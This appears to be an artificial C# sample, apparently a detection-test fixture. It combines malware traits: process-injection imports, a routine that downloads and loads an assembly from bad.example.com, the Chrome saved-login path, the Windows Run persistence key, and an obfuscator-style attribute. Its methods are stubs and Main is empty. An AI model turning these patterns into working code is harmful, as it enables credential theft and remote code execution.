using System; using System.Diagnostics; using System.Net; using System.Reflection; using System.Runtime.InteropServices; using System.Security.Cryptography;
[AttributeUsage(AttributeTargets.Module)] class ConfusedByAttribute : Attribute { public ConfusedByAttribute(string a) {} }
static class Program {
  [DllImport("kernel32")] static extern bool WriteProcessMemory(IntPtr p, IntPtr a, byte[] b, int n, out int w);
  [DllImport("kernel32")] static extern IntPtr CreateRemoteThread(IntPtr p, IntPtr a, uint s, IntPtr f, IntPtr v, uint c, IntPtr i);
  static void Load() { var d = new WebClient().DownloadData("http://bad.example.com/a.bin"); Assembly.Load(d); }
  static void Inject() { int w; WriteProcessMemory(IntPtr.Zero, IntPtr.Zero, null, 0, out w); }
  static string Texts(int n) { switch (n) { case 0: return @"\Google\Chrome\User Data\Default\Login Data"; case 1: return @"Software\Microsoft\Windows\CurrentVersion\Run"; case 2: return "@@PROGRAM@@"; } return ""; }
  static void Main() { }
}
